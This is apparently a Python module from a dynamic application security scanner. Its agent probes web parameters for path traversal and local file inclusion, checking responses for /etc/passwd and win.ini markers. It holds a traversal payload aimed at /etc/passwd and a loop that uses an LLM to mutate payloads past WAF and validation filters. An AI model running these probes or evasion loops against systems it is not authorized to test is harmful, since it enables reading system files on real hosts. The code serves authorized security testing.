"""
File read agent — path traversal and local file inclusion.
Payloads from lfi.yaml. LLM mutator generates encoding bypasses when WAF strips sequences.
"""

from __future__ import annotations

import re
from typing import TYPE_CHECKING, List, Optional
from urllib.parse import unquote

from dast.agents import probe_common
from dast.ai.agent_base import AgentFinding, VulnAgent
from dast.ai.mutator import build_mutator_context, next_payload
from dast.agents.block_detector import (
    ValidationFilterVerdict,
    detect_block,
    detect_validation_filter,
    synthesize_validation_evasions,
)
from dast.agents.payload_filter import get_filtered_payloads
from dast.payloads.loader import get_payloads, get_signatures
from dast.scanners.active_checks import _fmt_http_pair, _send
from dast.utils.logger import get_logger

if TYPE_CHECKING:
    import httpx
    from dast.scanners.active_checks import CheckTarget
    from dast.scanners.collaborator import CollaboratorService

logger = get_logger(__name__)


def _build_match_re() -> re.Pattern:
    sigs = get_signatures("lfi", "match_signatures")
    if not sigs:
        sigs = [r"root:.*:0:0:", r"\[fonts\]", r"\[boot loader\]"]
    return re.compile("|".join(sigs), re.IGNORECASE)


def _build_match_patterns() -> List[re.Pattern]:
    """One compiled regex per signature, so a match can be attributed to the
    signature family that produced it (``root:…:0:0:`` vs ``[fonts]``)."""
    sigs = get_signatures("lfi", "match_signatures")
    if not sigs:
        sigs = [r"root:.*:0:0:", r"\[fonts\]", r"\[boot loader\]"]
    return [re.compile(sig, re.IGNORECASE) for sig in sigs]


def _attributable_match(
    probe_text: str,
    baseline_text: Optional[str],
    patterns: List[re.Pattern],
) -> Optional[re.Match]:
    """Return the first file marker present in the probe response and ABSENT
    from the baseline. A marker the unmodified request already returns proves
    nothing about the payload; a new marker family does."""
    for pattern in patterns:
        match = pattern.search(probe_text)
        if match is None:
            continue
        if baseline_text is not None and pattern.search(baseline_text):
            continue
        return match
    return None


def _is_traversal_value(value: str) -> bool:
    """True when the parameter's captured value is itself a file-traversal
    payload — i.e. the request came from history already exploiting the bug."""
    decoded = value
    for _ in range(2):
        decoded = unquote(decoded)
    lowered = decoded.lower().replace("\\", "/")
    return (
        ".." in lowered
        or "/etc/passwd" in lowered
        or "win.ini" in lowered
        or "boot.ini" in lowered
    )





class FileReadAgent(VulnAgent):
    name = "File Read Agent"
    attack_type = "lfi"
    description = "Tests for path traversal and LFI with adaptive encoding bypass"

    async def run(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        collaborator: Optional["CollaboratorService"] = None,
    ) -> List[AgentFinding]:
        findings: List[AgentFinding] = []
        match_re = _build_match_re()
        match_patterns = _build_match_patterns()

        for param in target.params:
            finding = await self._probe_param(target, client, param, match_re, match_patterns)
            if finding:
                findings.append(finding)
                # Short-circuit once a deterministic file read is proven (matches
                # SqliAgent/NosqlAgent/SstiAgent): continuing to spray secondary
                # cookie/header params risks losing the confirmed finding to the
                # per-endpoint scan budget timeout.
                if finding.bypass_validation:
                    return findings

        return findings

    async def _probe_param(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        param: dict,
        match_re: re.Pattern,
        match_patterns: List[re.Pattern],
    ) -> Optional[AgentFinding]:
        seed = get_filtered_payloads("lfi", target) or (
            get_payloads("lfi", "unix") + get_payloads("lfi", "null_byte")
            + get_payloads("lfi", "canaries")
        )
        payloads_to_try = list(seed)
        directive = self.directive_for(target)
        encoding_hint = directive.encoding_hint if directive else ""
        if encoding_hint in ("backslash-path", "double-url-encoded"):
            hint_variants = synthesize_validation_evasions(
                "lfi",
                payloads_to_try[0] if payloads_to_try else "../../../../etc/passwd",
                ValidationFilterVerdict(is_filter=False),
                encoding_hint=encoding_hint,
            )
            payloads_to_try = hint_variants + [p for p in payloads_to_try if p not in hint_variants]

        tried: set = set()
        mutation_iteration = 0
        block_seen = False   # did an earlier probe hit a WAF / edge block?
        filter_seen = False  # did an earlier probe hit an HTTP 400/422 validation filter?
        filter_adapted_keys: set = set()
        confirmed_blocked_literals: set = set()
        last_defense: Optional[tuple[str, int, str]] = None
        tech_context = build_mutator_context(target, "lfi")
        original_value = str(param.get("value", ""))

        async def _send_value(value: str):
            # Shared dispatch (NO_PATH preset — historically no path injection).
            # Refresh rotating form CSRF / upload prerequisites when present so
            # multi-probe LFI tests on single-use CSRF forms do not 403 after probe #1.
            active_target = target
            if getattr(target, "csrf_form", None) or getattr(target, "upload_form", None):
                active_target = await probe_common.prepare_stateful_target(
                    target, client, param, _send
                )
            request = probe_common.build_probe_request(
                active_target, param, value, locations=probe_common.LOCATIONS_NO_PATH)
            if request is None:
                return None
            url, headers, body = request
            if param.get("location") == "query":
                return await _send(client, "GET", url, headers, None)
            return await _send(client, active_target.method, url, headers, body)

        # Lazy baseline: a clean parameter must not pay an extra request unless a
        # payload response actually contains a file marker. Fetched at most once.
        baseline_resp = None
        baseline_checked = False
        baseline_text: Optional[str] = None

        for iteration, payload in enumerate(payloads_to_try):
            if payload in tried:
                continue
            if confirmed_blocked_literals and any(tok in payload for tok in confirmed_blocked_literals):
                tried.add(payload)
                continue
            tried.add(payload)

            resp = await _send_value(payload)

            if resp is not None and match_re.search(resp.text):
                if not baseline_checked:
                    baseline_checked = True
                    try:
                        baseline_resp = await _send_value(original_value)
                    except Exception as exc:
                        logger.debug("failed to capture LFI baseline", error=str(exc))
                    if baseline_resp is not None:
                        baseline_text = baseline_resp.text

                attributable = _attributable_match(resp.text, baseline_text, match_patterns)
                if attributable is not None:
                    if block_seen:
                        self.observe("waf_bypass", payload=payload, signal="payload succeeded after prior block")
                    elif filter_seen:
                        self.observe(
                            "validation_filter_bypass",
                            payload=payload,
                            signal="payload bypassed HTTP 400/422 validation filter",
                        )
                    snippet = resp.text[
                        max(0, attributable.start() - 30):attributable.end() + 80
                    ].strip()
                    raw_request, raw_response = _fmt_http_pair(resp)
                    return AgentFinding(
                        title="Path Traversal / Local File Inclusion",
                        proof_level=3,
                        proof_step="canary_file",
                        severity="high",
                        cwe="CWE-22",
                        attack_type="lfi",
                        evidence=f"File content pattern detected for payload {payload!r}",
                        payload=payload,
                        parameter=param["name"],
                        url=target.url,
                        request_method=target.method,
                        bypass_validation=True,
                        raw_response_snippet=snippet,
                        raw_request=raw_request,
                        raw_response=raw_response,
                    )

                # The baseline itself may be an exploiting request captured from
                # history: if its value is already a traversal and its response
                # shows file content, the file read is proven by that request.
                if (
                    baseline_resp is not None
                    and _is_traversal_value(original_value)
                    and match_re.search(baseline_text or "")
                ):
                    m = match_re.search(baseline_text or "")
                    snippet = baseline_text[
                        max(0, m.start() - 30):m.end() + 80
                    ].strip() if m else ""
                    raw_request, raw_response = _fmt_http_pair(baseline_resp)
                    return AgentFinding(
                        title="Path Traversal / Local File Inclusion",
                        proof_level=3,
                        proof_step="canary_file",
                        severity="high",
                        cwe="CWE-22",
                        attack_type="lfi",
                        evidence=(
                            f"Captured request value {original_value!r} already reads a local "
                            f"file: the unmodified request returns file content."
                        ),
                        payload=original_value,
                        parameter=param["name"],
                        url=target.url,
                        request_method=target.method,
                        bypass_validation=True,
                        raw_response_snippet=snippet,
                        raw_request=raw_request,
                        raw_response=raw_response,
                    )

            if resp is not None:
                verdict = detect_block(resp.status_code, resp.text)
                if verdict.is_block:
                    if not block_seen:
                        self.observe("waf_block", payload=payload, signal=verdict.signal)
                    block_seen = True
                    last_defense = (payload, resp.status_code, resp.text[:400])
                else:
                    base_status = baseline_resp.status_code if baseline_resp is not None else None
                    vfilter = detect_validation_filter(
                        resp.status_code, resp.text, baseline_status=base_status
                    )
                    if vfilter.is_filter:
                        if not filter_seen:
                            self.observe("validation_filter", payload=payload, signal=vfilter.signal)
                        filter_seen = True
                        last_defense = (payload, resp.status_code, resp.text[:400])
                        for tok in vfilter.blocked_tokens:
                            if tok and tok in payload:
                                confirmed_blocked_literals.add(tok)
                        fkey = vfilter.blocked_tokens or (vfilter.signal[:60],)
                        if fkey not in filter_adapted_keys:
                            filter_adapted_keys.add(fkey)
                            evasions = [
                                ev
                                for ev in synthesize_validation_evasions(
                                    "lfi", payload, vfilter, encoding_hint=encoding_hint
                                )
                                if ev not in tried and ev not in payloads_to_try[iteration + 1:]
                            ]
                            if evasions:
                                payloads_to_try[iteration + 1:iteration + 1] = evasions

            if resp is not None and iteration >= len(payloads_to_try) - 1:
                mut_payload, mut_status, mut_snippet = (
                    last_defense
                    if last_defense is not None
                    else (payload, resp.status_code, resp.text[:400])
                )
                mutation = await next_payload(
                    attack_type="lfi",
                    original_payload=mut_payload,
                    parameter=param["name"],
                    response_status=mut_status,
                    response_snippet=mut_snippet,
                    iteration=mutation_iteration,
                    tried_payloads=list(tried),
                    tech_context=tech_context,
                )
                mutation_iteration += 1
                if mutation is None:
                    break
                logger.debug(
                    "LFI mutator", param=param["name"], action=mutation.action,
                    rationale=mutation.rationale,
                )
                payloads_to_try.append(mutation.payload)

        return None


from dast.ai.coordinator import Coordinator
Coordinator.register(FileReadAgent)
